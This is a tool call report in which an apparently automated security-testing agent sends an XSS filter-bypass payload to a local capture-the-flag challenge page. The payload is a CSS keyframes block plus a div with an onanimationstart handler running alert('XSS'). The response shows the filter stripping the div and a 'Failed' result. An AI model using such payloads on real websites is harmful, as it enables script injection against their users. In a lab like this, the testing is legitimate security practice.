# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: css_animation_event_bypass
- **Call ID**: 3IdSo5LXD7Ufyd0sDOodbWsbSjr

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<style>@keyframes x{from{color:red}to{color:blue}}</style><div style="animation-name:x" onanimationstart="alert('XSS')"></div>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32785/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/page)
[info] request packet (366 bytes):
GET /page?name=%3Cstyle%3E%40keyframes+x%7Bfrom%7Bcolor%3Ared%7Dto%7Bcolor%3Ablue%7D%7D%3C%2Fstyle%3E%3Cdiv+style%3D%22animation-name%3Ax%22+onanimationstart%3D%22alert%28%27XSS%27%29%22%3E%3C%2Fdiv%3E HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32785 is open
[info] dns: 425ns, connect: 462.106µs, server: 209.716305ms, total: 212.296754ms
[info] response: HTTP/1.0 200 OK (body size: 958)
[info] response packet [size:1113] saved to /home/djx/yakit-projects/temp/http-response-1889082152.txt
[info] response packet (1113 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 12:32:04 GMT
Content-Length: 958


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <style>@keyframes x{from{color:red}to{color:blue}}
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
